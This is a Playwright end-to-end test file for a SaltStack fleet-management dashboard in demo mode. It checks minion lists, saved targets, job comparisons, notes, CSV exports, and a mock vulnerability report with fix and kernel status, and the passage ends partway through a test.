import { expect, test, type Page } from '@playwright/test'
import { readFile } from 'node:fs/promises'

/** Opens the demo; ?demo signs in to the mock master directly. Most tests start at the minions list. */
async function openDemo(page: Page, path = '/minions') {
  await page.goto(`${path}${path.includes('?') ? '&' : '?'}demo`)
  await expect(page.getByRole('complementary').getByText('Demo', { exact: true })).toBeVisible()
}

test('the overview shows how the fleet is doing and what needs attention', async ({ page }) => {
  await openDemo(page, '/')
  await expect(page.getByRole('heading', { name: 'Overview' })).toBeVisible()
  const tile = (label: string) => page.getByRole('link', { name: new RegExp(label) })
  await expect(tile('Minions responding')).toContainText('5/6')
  await expect(tile('Drifted or failing')).toContainText('3')
  // what can be fixed leads, the rest is in the hint
  await expect(tile('Critical & high to fix').getByText('3', { exact: true })).toBeVisible()
  await expect(tile('Critical & high to fix')).toContainText('1 without a fix · 1 on a kernel not running')
  await expect(tile('Failed jobs, last day')).toBeVisible()

  // worst first, each pointing where it gets fixed
  const items = page.getByRole('listitem').filter({ has: page.getByRole('link', { name: /See them|Upgrade|Review keys|Remediate|See jobs/ }) })
  await expect(items.first()).toContainText('1 minion not responding')
  await expect(items.first()).toContainText('cache-01')
  await page.getByRole('link', { name: 'Remediate' }).click()
  await expect(page).toHaveURL(/\/compliance$/)

  // a stat opens its page
  await page.getByRole('link', { name: 'Overview' }).click()
  // once the minions have answered, the tile leads to the ones that didn't
  await expect(tile('Minions responding')).toContainText('1 not responding')
  await tile('Minions responding').click()
  await expect(page).toHaveURL(/\/minions\?status=down$/)
  await expect(page.getByRole('cell', { name: /^cache-01( |$)/ })).toBeVisible()
})

test('an old link to the minions list with filters still opens it', async ({ page }) => {
  await openDemo(page, '/?q=db')
  await expect(page).toHaveURL(/\/minions\?q=db$/)
  await expect(page.getByPlaceholder('Filter by id, OS, IP or role…')).toHaveValue('db')
})

test('minions overview shows the fleet and flags old Salt versions', async ({ page }) => {
  await openDemo(page)
  await expect(page.getByRole('heading', { name: 'Minions' })).toBeVisible()
  await expect(page.getByText('1 minion is behind the master (3007.1)')).toBeVisible()
  await expect(page.getByRole('cell', { name: 'web-01', exact: true })).toBeVisible()
  // the fleet breakdown filters the table
  await page.getByRole('button', { name: /3006\.9/ }).click()
  await expect(page.getByRole('cell', { name: 'mon-01', exact: true })).toBeVisible()
  await expect(page.getByRole('cell', { name: 'web-01', exact: true })).toBeHidden()
})

test('minion filters are kept in the URL and survive going back', async ({ page }) => {
  await openDemo(page)
  await page.getByPlaceholder('Filter by id, OS, IP or role…').fill('db')
  await page.getByRole('button', { name: /3007\.1/ }).click()
  await expect(page).toHaveURL(/q=db/)
  await expect(page).toHaveURL(/facet=salt%3A3007\.1/)
  await page.getByRole('cell', { name: /^db-01( |$)/ }).click()
  await expect(page).toHaveURL(/\/minions\/db-01$/)
  await page.goBack()
  await expect(page.getByPlaceholder('Filter by id, OS, IP or role…')).toHaveValue('db')
  await expect(page.getByText('Salt: 3007.1')).toBeVisible()
  await expect(page.getByRole('cell', { name: /^db-01( |$)/ })).toBeVisible()
  await expect(page.getByRole('cell', { name: 'web-01', exact: true })).toBeHidden()
})

test('a minion page keeps its tab and filter in the URL and links back to the filtered list', async ({ page }) => {
  await openDemo(page)
  await page.getByPlaceholder('Filter by id, OS, IP or role…').fill('db')
  await page.getByRole('cell', { name: /^db-01( |$)/ }).click()
  await page.getByRole('button', { name: 'Pillar', exact: true }).click()
  await expect(page).toHaveURL(/tab=pillar/)
  await page.getByPlaceholder('Filter keys…').fill('postgres')
  await expect(page).toHaveURL(/\/minions\/db-01\?tab=pillar&q=postgres$/)
  await page.reload()
  await expect(page.getByRole('button', { name: 'Pillar', exact: true })).toHaveAttribute('aria-pressed', 'true')
  await expect(page.getByPlaceholder('Filter keys…')).toHaveValue('postgres')
  await page.getByRole('main').getByRole('link', { name: 'Minions' }).click()
  await expect(page).toHaveURL(/\/minions\?(demo=&)?q=db$/)
  await expect(page.getByRole('cell', { name: 'web-01', exact: true })).toBeHidden()
})

test('two minions picked on the list can be compared', async ({ page }) => {
  await openDemo(page)
  await page.getByRole('checkbox', { name: 'Select web-01' }).check()
  await page.getByRole('checkbox', { name: 'Select db-01' }).check()
  await page.getByRole('button', { name: 'Compare' }).click()
  await expect(page).toHaveURL(/\/minions\/compare\?a=/)
  await expect(page.getByRole('row', { name: /^os Ubuntu Debian$|^os Debian Ubuntu$/ })).toBeVisible()
  await expect(page.getByRole('row', { name: /^postgresql-15/ })).toContainText('missing')
  // names and addresses are set apart until asked for
  await expect(page.getByRole('row', { name: /^id / })).toHaveCount(0)
  await page.getByLabel('Show names, addresses and ids').check()
  await expect(page.getByRole('row', { name: /^id / })).toBeVisible()
})

test('minions picked on the list open Run with them as a list target', async ({ page }) => {
  await openDemo(page)
  await page.getByPlaceholder('Filter by id, OS, IP or role…').fill('web')
  await page.getByRole('checkbox', { name: /Select all \d+ shown minions/ }).check()
  // the selection survives a different filter
  await page.getByPlaceholder('Filter by id, OS, IP or role…').fill('db-01')
  await page.getByRole('checkbox', { name: 'Select db-01' }).check()
  await expect(page.getByText(/^\d+ selected/)).toContainText('(2 not shown by the filter)')
  await page.getByRole('button', { name: 'Run on selected' }).click()
  await expect(page).toHaveURL(/\/run\?/)
  await expect(page.getByLabel('Target')).toHaveValue('db-01,web-01,web-02')
  await expect(page.getByText('3 minions:')).toBeVisible()
})

test('the filtered minions list saves as a target, filters by it and opens Run with it', async ({ page }) => {
  await openDemo(page, '/minions?facet=role:web')
  await page.getByRole('button', { name: 'Save as target…' }).click()
  await expect(page.getByText('grain: roles:web')).toBeVisible()
  await page.getByLabel('Name').fill('Web tier')
  await page.getByRole('button', { name: 'Save', exact: true }).click()

  // the list is now the saved target, which matches the same minions
  await expect(page).toHaveURL(/\/minions\?(demo=&)?target=Web\+tier$/)
  await expect(page.getByLabel('Saved target')).toHaveValue('Web tier')
  await expect(page.getByRole('cell', { name: 'web-01', exact: true })).toBeVisible()
  await expect(page.getByRole('cell', { name: 'web-02', exact: true })).toBeVisible()
  await expect(page.getByRole('cell', { name: /^db-01( |$)/ })).toBeHidden()

  // a pick on top of it joins them
  await page.getByRole('button', { name: /^Ubuntu 24\.04/ }).click()
  await page.getByRole('button', { name: 'Save as target…' }).click()
  await expect(page.getByText('compound: G@roles:web and G@os:Ubuntu and G@osrelease:24.04')).toBeVisible()
  await page.getByRole('button', { name: 'Cancel' }).click()

  // the search isn't a target, so what it shows saves as a list
  await openDemo(page)
  await page.getByPlaceholder('Filter by id, OS, IP or role…').fill('debian')
  await page.getByRole('button', { name: 'Save as target…' }).click()
  await expect(page.getByText(/The search isn’t a target Salt can read, so this saves the 2 minions/)).toBeVisible()
  await page.getByLabel('Name').fill('Debian now')
  await page.getByRole('button', { name: 'Save', exact: true }).click()
  await expect(page).toHaveURL(/target=Debian\+now$/)
  await expect(page.getByPlaceholder('Filter by id, OS, IP or role…')).toHaveValue('')
  await expect(page.getByRole('cell', { name: /^db-01( |$)/ })).toBeVisible()
  await expect(page.getByRole('cell', { name: /^cache-01( |$)/ })).toBeVisible()
  await expect(page.getByRole('cell', { name: 'web-01', exact: true })).toBeHidden()

  await page.getByRole('link', { name: 'Run on it' }).click()
  await expect(page).toHaveURL(/\/run\?/)
  await expect(page.getByLabel('Target')).toHaveValue('cache-01,db-01')
  await expect(page.getByText('2 minions:')).toBeVisible()
})

test('a job compares with another run of it, minion by minion', async ({ page }) => {
  await openDemo(page, '/jobs')
  await page.getByRole('row').filter({ hasText: /^\s*state\.apply\s*web-\*\s*pipo/ }).click()
  await expect(page).toHaveURL(/\/jobs\/\d{20}$/)
  const real = page.url().split('/').pop()!
  await page.getByRole('button', { name: 'Compare with…' }).click()
  // the dry run before it, on the same target
  await page.getByRole('button', { name: /^test=True\s+on web-\*/ }).click()
  await expect(page).toHaveURL(new RegExp(`/jobs/compare\\?a=\\d{20}&b=${real}$`))
  await expect(page.getByText('These ran different commands')).toBeVisible()
  await expect(page.getByText('2 of 2 minions differ')).toBeVisible()

  const web01 = page.getByRole('listitem', { name: 'web-01' })
  await expect(web01.getByRole('button').first()).toContainText(/→\s*changed$/)
  await expect(web01.getByRole('row', { name: /file\.managed \/etc\/motd/ })).toContainText('The file /etc/motd is set to be changed')
  const web02 = page.getByRole('listitem', { name: 'web-02' })
  await expect(web02.getByRole('button').first()).toContainText(/→\s*failed$/)
  await expect(web02.getByRole('row', { name: /service\.running nginx/ })).toContainText('failed')

  // swapped, the newer run is on the left
  await page.getByRole('button', { name: 'Swap' }).click()
  await expect(page).toHaveURL(new RegExp(`/jobs/compare\\?a=${real}&b=\\d{20}$`))
  await expect(web02.getByRole('button').first()).toContainText(/web-02failed\s*→/)
})

test('a job the master no longer keeps says so', async ({ page }) => {
  await openDemo(page, '/jobs/20200101000000000000')
  await expect(page.getByText(/No job 20200101000000000000 is kept/)).toBeVisible()
})

test('a note on a minion shows on its page and in the list, and is searched', async ({ page }) => {
  await openDemo(page, '/minions/db-01')
  await expect(page.getByLabel('Note')).toContainText('Owner: DBA team (olga)')
  await page.getByRole('button', { name: 'Edit note' }).click()
  await page.getByLabel('Note for the team').fill('Owner: DBA team. Backups run at 02:00; no patching then.')
  await page.getByRole('button', { name: 'Save note' }).click()
  await expect(page.getByLabel('Note')).toHaveText('Owner: DBA team. Backups run at 02:00; no patching then.')
  await expect(page.getByText(/^demo, /)).toBeVisible()

  // a minion without one can get one (in the page: the demo keeps notes until it reloads)
  await page.getByRole('main').getByRole('link', { name: 'Minions' }).click()
  await page.getByRole('cell', { name: 'web-01', exact: true }).click()
  await page.getByRole('button', { name: 'Add a note' }).click()
  await page.getByLabel('Note for the team').fill('Front door: the load balancer health-checks it')
  await page.getByRole('button', { name: 'Save note' }).click()
  await expect(page.getByLabel('Note')).toHaveText('Front door: the load balancer health-checks it')

  // the list shows them under the minion, and the search finds them
  await page.getByRole('main').getByRole('link', { name: 'Minions' }).click()
  await expect(page.getByRole('row', { name: /web-01/ })).toContainText('Front door')
  await page.getByPlaceholder('Filter by id, OS, IP or role…').fill('backups')
  await expect(page.getByRole('cell', { name: /^db-01/ })).toBeVisible()
  await expect(page.getByRole('cell', { name: /^web-01/ })).toBeHidden()

  // cleared and saved, it's gone
  await page.getByPlaceholder('Filter by id, OS, IP or role…').fill('')
  await page.getByRole('cell', { name: /^web-01/ }).click()
  await page.getByRole('button', { name: 'Edit note' }).click()
  await page.getByLabel('Note for the team').fill('')
  await page.getByRole('button', { name: 'Save note' }).click()
  await expect(page.getByRole('button', { name: 'Add a note' })).toBeVisible()
  await expect(page.getByLabel('Note', { exact: true })).toBeHidden()
})

test('the filtered minions list downloads as CSV', async ({ page }) => {
  await openDemo(page)
  await page.getByPlaceholder('Filter by id, OS, IP or role…').fill('web')
  await expect(page.getByRole('cell', { name: /^db-01( |$)/ })).toBeHidden()
  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Export CSV' }).click()
  const file = await download
  expect(file.suggestedFilename()).toMatch(/^minions-\d{4}-\d{2}-\d{2}\.csv$/)
  const lines = (await readFile(await file.path(), 'utf8')).trim().split('\r\n')
  expect(lines[0]).toMatch(/^minion,status,os,os_release,kernel,ipv4,cpus,memory_mb,virtual,roles,salt_version/)
  expect(lines.slice(1).map((l) => l.split(',')[0])).toEqual(expect.arrayContaining(['web-01', 'web-02']))
  expect(lines.some((l) => l.startsWith('db-01,'))).toBe(false)
})

test('vulnerabilities are listed by severity and a fix opens Run with the upgrade', async ({ page }) => {
  await openDemo(page)
  // the minions list links each minion's counts to its Vulnerabilities tab
  await page.getByRole('row', { name: /db-01/ }).getByRole('link', { name: /1 critical/ }).click()
  await expect(page).toHaveURL(/\/minions\/db-01\?tab=vulns$/)
  await expect(page.getByRole('cell', { name: 'postgresql-15 15.8-0+deb12u1', exact: true })).toBeVisible()
  await page.getByRole('link', { name: 'All minions →' }).click()
  await expect(page).toHaveURL(/\/vulnerabilities\?view=minions&q=db-01$/)
  await page.getByRole('button', { name: 'Show vulnerabilities on db-01' }).click()
  await expect(page.getByRole('cell', { name: 'postgresql-15 15.8-0+deb12u1', exact: true })).toBeVisible()

  await page.getByRole('button', { name: 'By vulnerability' }).click()
  await page.getByPlaceholder('Filter by CVE, package or text…').fill('')
  await page.getByRole('button', { name: 'High', exact: true }).click()
  await expect(page).toHaveURL(/severity=high/)
  await expect(page.getByRole('row', { name: /DEMO-2026-0144/ })).toBeVisible()
  await expect(page.getByRole('row', { name: /DEMO-2026-0101/ })).toBeHidden()

  // the export has the page's filters
  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Export CSV' }).click()
  const file = await download
  expect(file.suggestedFilename()).toMatch(/^vulnerabilities-\d{4}-\d{2}-\d{2}\.csv$/)
  const lines = (await readFile(await file.path(), 'utf8')).trim().split('\r\n')
  expect(lines[0]).toBe('minion,os,package,installed_packages,installed_version,vulnerability,cves,severity,cvss,fixed_in,fix_due,summary,inventory_at,kernel')
  expect(lines.slice(1).map((l) => l.split(',').slice(0, 3).join(','))).toEqual([
    'mon-01,rocky 9.4,sudo',
    'web-01,ubuntu 24.04,nginx',
    'web-01,ubuntu 24.04,sudo',
    'web-01,ubuntu 24.04,linux',
    'web-01,ubuntu 24.04,linux',
    'web-01,ubuntu 24.04,linux',
    'web-02,ubuntu 24.04,nginx',
    'web-02,ubuntu 24.04,sudo',
    'web-02,ubuntu 24.04,linux',
    'worker-01,ubuntu 22.04,sudo',
    'worker-01,ubuntu 22.04,linux',
  ])

  await page.getByRole('button', { name: 'All', exact: true }).click()
  await page.getByLabel('Fix availability').selectOption('Fix available')
  await expect(page).toHaveURL(/fix=1/)
  await expect(page.getByRole('row', { name: /DEMO-2025-0912/ })).toBeHidden()
  await page.getByRole('button', { name: 'Show minions with DEMO-2026-0144' }).click()
  // web-02 already has the fixed nginx, so only web-01 gets the upgrade
  await page.getByRole('link', { name: 'Upgrade on 1 minion' }).click()
  await expect(page).toHaveURL(/\/run\?/)
  await expect(page.getByLabel('Target')).toHaveValue('web-01')
  await expect(page.getByLabel('Function')).toHaveValue('pkg.install')
  await expect(page.getByLabel('Arguments')).toHaveValue(`pkgs='["nginx","nginx-common"]' only_upgrade=True`)
})

test('vulnerabilities with a fix are counted, filtered and exported apart from those without one', async ({ page }) => {
  // a link from before there was a choice still means the ones with a fix
  await openDemo(page, '/vulnerabilities?fix=1')
  const fix = page.getByLabel('Fix availability')
  const rows = page.getByRole('button', { name: /^Show minions with DEMO-/ })
  const tile = (label: string) => page.getByTitle(label, { exact: true }).locator('xpath=../../..')
  await expect(fix).toHaveValue('1')
  await expect(rows).toHaveCount(6)
  await expect(tile('Fix available').getByText('6', { exact: true })).toBeVisible()
  await expect(tile('Fix available')).toContainText('1 critical · 2 high')

  // the list has as many without a fix as the count above it; nginx has one on web-01, so it isn't there
  await openDemo(page, '/vulnerabilities?fix=0')
  await expect(fix).toHaveValue('0')
  await expect(rows).toHaveCount(3)
  await expect(tile('No fix yet').getByText('3', { exact: true })).toBeVisible()
  await expect(tile('No fix yet')).toContainText('0 critical · 1 high')
  await expect(page.getByRole('row', { name: /DEMO-2026-0211/ })).toContainText('no fix yet')
  await expect(page.getByRole('row', { name: /DEMO-2026-0144/ })).toBeHidden()

  // the export is per minion: web-02's nginx has no fix there
  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Export CSV' }).click()
  const lines = (await readFile(await (await download).path(), 'utf8')).trim().split('\r\n').slice(1)
  expect(lines.filter((l) => !l.includes(',tar,')).map((l) => l.split(',').slice(0, 3).join(','))).toEqual(['mon-01,rocky 9.4,grep', 'web-01,ubuntu 24.04,linux', 'web-02,ubuntu 24.04,nginx', 'web-02,ubuntu 24.04,linux', 'worker-01,ubuntu 22.04,linux', 'worker-01,ubuntu 22.04,curl'])

  // by minion: those with at least one vulnerability without a fix; tar is db-01's and cache-01's only one
  await page.getByRole('button', { name: 'Show minions with DEMO-2025-0912' }).click()
  await page.getByRole('button', { name: 'Accept risk…' }).click()
  await page.getByPlaceholder(/The service isn't exposed/).fill('not used')
  await page.getByRole('button', { name: 'Accept risk', exact: true }).click()
  await expect(page.getByRole('button', { name: /minions with DEMO-2025-0912/ })).toHaveCount(0)
  await page.getByRole('button', { name: 'By minion' }).click()
  const minions = page.getByRole('button', { name: /^Show vulnerabilities on / })
  await expect(minions).toHaveCount(4)
  await expect(page.getByRole('button', { name: /^Show vulnerabilities on (db|cache)-01/ })).toHaveCount(0)
  await fix.selectOption('Any fix status')
  await expect(page).not.toHaveURL(/fix=/)
  await expect(minions).toHaveCount(6)
})

test('kernels that are not running are labelled, counted and exported apart from what can be fixed', async ({ page }) => {
  await openDemo(page, '/vulnerabilities')
  const rows = page.getByRole('button', { name: /^Show minions with DEMO-/ })
  const tile = (label: string) => page.getByTitle(label, { exact: true }).locator('xpath=../../..')
  const exported = async () => {
    const download = page.waitForEvent('download')
    await page.getByRole('button', { name: 'Export CSV' }).click()
    return (await readFile(await (await download).path(), 'utf8')).trim().split('\r\n').slice(1)
  }
  await expect(tile('Kernel not running').getByText('1', { exact: true })).toBeVisible()
  await expect(tile('Kernel not running')).toContainText('0 critical · 1 high')
  // in the running kernel of two minions, so it's labelled as that
  await expect(page.getByRole('row', { name: /DEMO-2026-0211/ })).toContainText('running kernel')
  await expect(page.getByRole('row', { name: /DEMO-2026-0211/ })).toContainText('no fix yet')

  // a filter of its own, in the address and the export
  await page.getByLabel('Fix availability').selectOption('Kernel not running')
  await expect(page).toHaveURL(/fix=inactive/)
  await expect(rows).toHaveCount(1)
  const old = page.getByRole('row', { name: /DEMO-2026-0198/ })
  await expect(old).toContainText('kernel not running')
  await expect(old).toContainText('not counted as fixable')
  await expect(old).not.toContainText(/no fix yet|fix available/)
  const columns = (l: string) => [l.split(',')[0], l.split(',')[4], l.split(',')[5], l.split(',')[9], l.split(',').at(-1)]
  expect((await exported()).map(columns)).toEqual([
    ['web-01', '6.8.0-45.45', 'DEMO-2026-0198', '6.8.0-48.48', 'not running'],
    ['web-01', '6.8.0-45.45', 'DEMO-2026-0211', '', 'not running'],
  ])
  // opened: the version with the fix, and nothing to upgrade
  await rows.click()
  const installed = page.getByRole('row', { name: /^web-01 linux 6\.8\.0-45\.45 kernel not running 6\.8\.0-48\.48/ })
  await expect(installed).toBeVisible()
  await expect(page.getByRole('link', { name: /^Upgrade on/ })).toHaveCount(0)
  await page.getByRole('button', { name: 'By minion' }).click()
  const minions = page.getByRole('button', { name: /^Show vulnerabilities on / })
  await expect(minions).toHaveCount(1)
  await expect(minions).toHaveAccessibleName('Show vulnerabilities on web-01')

  // without a filter, the last column says what each kernel is, and nothing for other packages
  await page.getByLabel('Fix availability').selectOption('Any fix status')
  const kernels = (await exported()).filter((l) => l.split(',').at(-1))
  expect(kernels.map(columns).map(([minion, version, , , kernel]) => `${minion} ${version} ${kernel}`)).toEqual([
    'mon-01 5.14.0-503.11.1.el9_5 running',
    'web-01 6.8.0-45.45 not running',
    'web-01 6.8.0-45.45 not running',
    'web-01 6.8.0-48.48 running',
    'web-02 6.8.0-48.48 running',
    'worker-01 5.15.0-126.136 not a kernel',
  ])
})

test("what has no fix yet says why on Ubuntu, in Ubuntu's own words", async ({ page }) => {
  await openDemo(page, '/vulnerabilities')
  const row = (id: string) => page.getByRole('row', { name: new RegExp(id) })
  await expect(row('DEMO-2026-0211')).toContainText('no fix yet · fix on its way')
  await expect(row('DEMO-2026-0211').getByText('fix on its way')).toHaveAttribute('title', /^Ubuntu's status: pending\./)
  // nothing where an upgrade fixes it, or for another distribution
  await expect(row('DEMO-2026-0101')).toContainText('fix available')
  await expect(row('DEMO-2026-0101')).not.toContainText('no fix yet')
  await expect(row('DEMO-2025-0977')).toContainText('no fix yet')
  await expect(row('DEMO-2025-0977')).not.toContainText('no fix yet ·')

  // one for each release, and none on the Debian minions
  await expect(row('DEMO-2025-0912')).toContainText('no fix yet · status differs')
  await page.getByRole('button', { name: 'Show minions with DEMO-2025-0912' }).click()
  await expect(page.getByRole('row', { name: /^web-01 tar/ })).toContainText('no fix yet · deferred')
  await expect(page.getByRole('row', { name: /^worker-01 tar/ })).toContainText("no fix yet · won't be fixed")
  await expect(page.getByRole('row', { name: /^db-01 tar/ })).toHaveText(/no fix yet$/)
  // where they're from, as their licence asks
  const credit = page.getByTestId('ubuntu-credit')
  await expect(credit).toHaveText("Ubuntu's status is from Canonical's security notices, CC BY-SA 4.0.")
  await expect(credit.getByRole('link', { name: "Canonical's security notices" })).toHaveAttribute('href', 'https://github.com/canonical/ubuntu-security-notices')
  // it changes no count
  await page.getByLabel('Fix availability').selectOption('No fix yet')
  await expect(page.getByRole('button', { name: /minions with DEMO-/ })).toHaveCount(3)

  // the same on a minion's own page, next to the label of its kernel
  await openDemo(page, '/minions/worker-01?tab=vulns')
  const kernel = page.getByRole('row', { name: /DEMO-2026-0211/ })
  await expect(kernel).toContainText('not a kernel')
  await expect(kernel).toContainText('no fix yet · fix on its way')
  await expect(page.getByRole('row', { name: /DEMO-2026-0203/ })).toContainText('no fix yet · needs fixing')
  await expect(page.getByTestId('ubuntu-credit')).toBeVisible()
  await openDemo(page, '/minions/mon-01?tab=vulns')
  await expect(page.getByTestId('finding-totals')).toBeVisible()
  await expect(page.getByTestId('ubuntu-credit')).toHaveCount(0)
})

test("a server that doesn't answer once leaves the page as it is while Ubuntu's statuses are looked up", async ({ page }) => {
  const vuln = { id: 'UBUNTU-CVE-2026-10001', cves: ['CVE-2026-10001'], severity: 'high', score: 7.5, summary: 'A flaw in the kernel' }
  const finding = () => ({ package: 'linux', version: '7.0.0-56.56', binaries: [], fixed: null, kernel: 'running', ubuntu: down === null ? 'pending' : 'unknown', ubuntuAsOf: null, dueAt: null })
  const counts = { critical: 0, high: 1, medium: 0, low: 0, unknown: 0, fixable: 0, inactive: 0 }
  const minion = { minion: 'web-01', jid: '1', scannedAt: '2026-11-01T09:00:00Z', os: 'ubuntu 26.04', ecosystem: 'Ubuntu:26.04:LTS', kernel: '7.0.0-56-generic', kernelInstalled: true, kernelChecked: true, packages: 1, error: null, counts, cves: 1, findings: 1, overdue: [], dueSoon: [] }
  // null once the lookup is done
  let down: boolean | null = false
  const asked = { list: 0, one: 0 }
  const status = () => ({ updating: false, progress: null, builtAt: '2026-11-01T10:00:00Z', error: null, unchecked: 0, ubuntu: { lookingUp: down !== null, progress: null, failed: 0, error: null }, deadlines: {} })
  const answers: Record<string, () => object> = {
    '/api/config': () => ({ mode: 'server', setupRequired: false, sso: null, passwordLogin: 'all' }),
    '/api/me': () => ({ user: { id: 'u', name: 'ann', username: 'ann', role: 'admin' }, perms: ['.*', '@wheel', '@runner'], expiresAt: null }),
    '/api/vulns': () => ({ ...status(), totals: { cves: 1, findings: 1 }, minions: [minion], vulns: [{ ...vuln, ...finding(), packages: ['linux'], minions: 1, fixable: 0, overdue: 0 }], accepted: [] }),
    '/api/vulns/trend': () => ({ days: [] }),
    '/api/vulns/scheduled': () => ({ scheduled: true }),
    [`/api/vulns/by-id/${vuln.id}`]: () => ({ ...status(), vuln, minions: [{ minion: 'web-01', ...finding() }], acceptance: null }),
  }
  await page.route(/\/api\//, async (route) => {
    const path = new URL(route.request().url()).pathname
    if (path === '/api/vulns') asked.list++
    if (path.startsWith('/api/vulns/by-id/')) asked.one++
    if (down && path.startsWith('/api/vulns')) return route.fulfill({ status: 502, json: { error: 'Bad gateway' } })
    return answers[path] ? route.fulfill({ json: answers[path]() }) : route.fulfill({ status: 404, json: {} })
  })
  await page.clock.install()
  await page.goto('/vulnerabilities')
  await expect(page.getByTestId('ubuntu-lookup')).toContainText("Looking up Ubuntu's own status")
  await page.getByRole('button', { name: `Show minions with ${vuln.id}` }).click()
  await page.getByRole('button', { name: 'Accept risk…' }).click()
  const note = page.getByPlaceholder(/The service isn't exposed/)
  await note.fill('half a note')

  /** the next time the page asks for both, and has its answers */
  const poll = async () => {
    const [list, one] = [asked.list, asked.one]
    await expect(async () => {
      await page.clock.runFor(1000)
      expect(asked.list).toBeGreaterThan(list)
      expect(asked.one).toBeGreaterThan(one)
    }).toPass()
    await page.clock.runFor(100)
  }
  await poll()
  await expect(note).toHaveValue('half a note')
  down = true
  for (let i = 0; i < 2; i++) {
    await poll()
    await expect(note).toHaveValue('half a note')
    await expect(page.getByText('Bad gateway')).toHaveCount(0)
  }
  // and it has them once the server is back
  down = null
  await poll()
  await expect(note).toHaveValue('half a note')
  await expect(page.getByText('fix on its way')).toHaveCount(2)
  await expect(page.getByTestId('ubuntu-lookup')).toHaveCount(0)
  const { list, one } = asked
  await page.clock.runFor(20_000)
  expect(asked).toEqual({ list, one })
})

test('a minion with two kernels lists the same vulnerability once for each, and says which one runs', async ({ page }) => {
  await openDemo(page, '/vulnerabilities?view=minions&q=web-01')
  await page.getByRole('button', { name: 'Show vulnerabilities on web-01' }).click()
  // the table of findings is inside the one of minions
  const findings = page.getByRole('table').last().getByRole('row').filter({ has: page.getByRole('cell', { name: /^DEMO-/ }) })
  const twice = findings.filter({ hasText: 'DEMO-2026-0211' })
  const shown = async () => {
    await expect(findings).toHaveCount(7)
    await expect(twice).toHaveCount(2)
    await expect(twice.nth(0)).toContainText('6.8.0-45.45kernel not running')
    await expect(twice.nth(1)).toContainText('6.8.0-48.48running kernel')
  }
  await shown()
  await expect(page.getByTestId('running-kernel')).toHaveText('Running kernel: 6.8.0-48-generic')
  // rendered again by a filter, then opened again
  await page.getByLabel('Fix availability').selectOption('Kernel not running')
  await shown()
  await page.getByRole('button', { name: 'High', exact: true }).click()
  await shown()
  await page.getByRole('button', { name: 'Hide vulnerabilities on web-01' }).click()
  await expect(findings).toHaveCount(0)
  await page.getByRole('button', { name: 'Show vulnerabilities on web-01' }).click()
  await shown()

  // opened by vulnerability: each kernel has its row, and the headers of another minion are no kernel
  await openDemo(page, '/vulnerabilities?q=DEMO-2026-0211')
  await page.getByRole('button', { name: 'Show minions with DEMO-2026-0211' }).click()
  await expect(page.getByRole('row', { name: /^web-01 linux/ })).toHaveCount(2)
  await expect(page.getByRole('row', { name: /^worker-01 linux/ })).toContainText('not a kernel')
  await expect(page.getByRole('row', { name: /DEMO-2026-0211/ }).getByText('3', { exact: true })).toBeVisible()

  // its packages too, and a minion scanned before the kernel was asked says nothing
  await openDemo(page, '/minions/web-01?tab=packages')
  await page.getByLabel('Filter packages').fill('linux')
  const linux = page.getByRole('row', { name: /^linux linux-modules/ })
  await expect(linux).toHaveCount(2)
  await expect(linux.filter({ hasText: '6.8.0-45.45kernel not running' })).toContainText('2 vulns')
  await expect(linux.filter({ hasText: '6.8.0-45.45kernel not running' })).not.toContainText('with a fix')
  await expect(linux.filter({ hasText: '6.8.0-48.48running kernel' })).toContainText('1 vuln')
  // the signed image of the running kernel has none under its own name
  await expect(page.getByRole('row', { name: /^linux-signed .* 6\.8\.0-48\.48 running kernel/ })).toContainText('listed under linux')
  // filtered away and back: no row is left over or missing
  await page.getByLabel('Filter packages').fill('nginx')
  await expect(page.getByRole('row')).toHaveCount(1 + 1)
  await page.getByLabel('Filter packages').fill('')
  await expect(page.getByRole('row')).toHaveCount(1 + 14)
  await page.getByLabel('With vulnerabilities').check()
  await expect(page.getByRole('row')).toHaveCount(1 + 6)
  await expect(linux).toHaveCount(2)
  await openDemo(page, '/minions/db-01?tab=vulns')
  await expect(page.getByTestId('finding-totals')).toBeVisible()
  await expect(page.getByTestId('running-kernel')).toHaveCount(0)
})

test("a running kernel that OSV.dev doesn't know isn't shown as one without vulnerabilities", async ({ page }) => {
  const why = "OSV.dev can't tell which vulnerabilities the running kernel's package has, so not all of them are listed"
  await openDemo(page, '/minions/worker-01?tab=vulns')
  await expect(page.getByTestId('running-kernel')).toHaveText(`Running kernel: 6.8.0-48-generic; ${why}`)
  await openDemo(page, '/minions/worker-01?tab=packages')
  const kernel = page.getByRole('row', { name: /^linux-hwe-6\.8 .* running kernel/ })
  await expect(kernel).toContainText('not checked')
  await expect(kernel).not.toContainText('none known')

  // with every risk accepted, neither the fleet nor the minion is shown as clean
  await openDemo(page, '/vulnerabilities')
  const open = page.getByRole('button', { name: /^Show minions with DEMO-/ })
  await expect(open).toHaveCount(10)
  for (let left = 10; left > 0; left--) {
    await open.first().click()
    await page.getByRole('button', { name: 'Accept risk…' }).click()
    await page.getByPlaceholder(/The service isn't exposed/).fill('not used')
    await page.getByRole('button', { name: 'Accept risk', exact: true }).click()
    await expect(open).toHaveCount(left - 1)
  }
  await expect(page.getByText("That says nothing about the running kernel of 1 minion, which isn't checked.")).toBeVisible()
  await page.getByRole('button', { name: 'By minion' }).click()
  await expect(page.getByRole('row', { name: /worker-01/ })).toContainText('none known, kernel unchecked')
  await page.getByRole('navigation').getByRole('link', { name: 'Minions', exact: true }).click()
  await expect(page.getByRole('row', { name: /worker-01/ })).toContainText('none known, kernel unchecked')
})

test('the last scan of a schedule names the vulnerabilities only on a kernel not running apart', async ({ page }) => {
  await openDemo(page, '/schedules')
  const scan = page.getByRole('link', { name: /with a fix/ })
  await expect(scan).toContainText('1 critical3 high3 with a fix1 more only on a kernel not running')
})

test('the number of CVEs and findings is above the list, for the whole report and for one minion', async ({ page }) => {
  const definition = 'A finding is one vulnerability in one package version on one minion, a row in the CSV export.'
  await openDemo(page, '/vulnerabilities')
  const whole = page.getByTestId('finding-totals').first()
  await expect(whole).toHaveText(`In the whole report, whatever the filters: 10 CVEs in 25 package findings, accepted ones left out. ${definition}`)

  // as many as the export has rows, and the filters leave it alone
  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Export CSV' }).click()
  expect((await readFile(await (await download).path(), 'utf8')).trim().split('\r\n').slice(1)).toHaveLength(25)
  await page.getByLabel('Fix availability').selectOption('No fix yet')
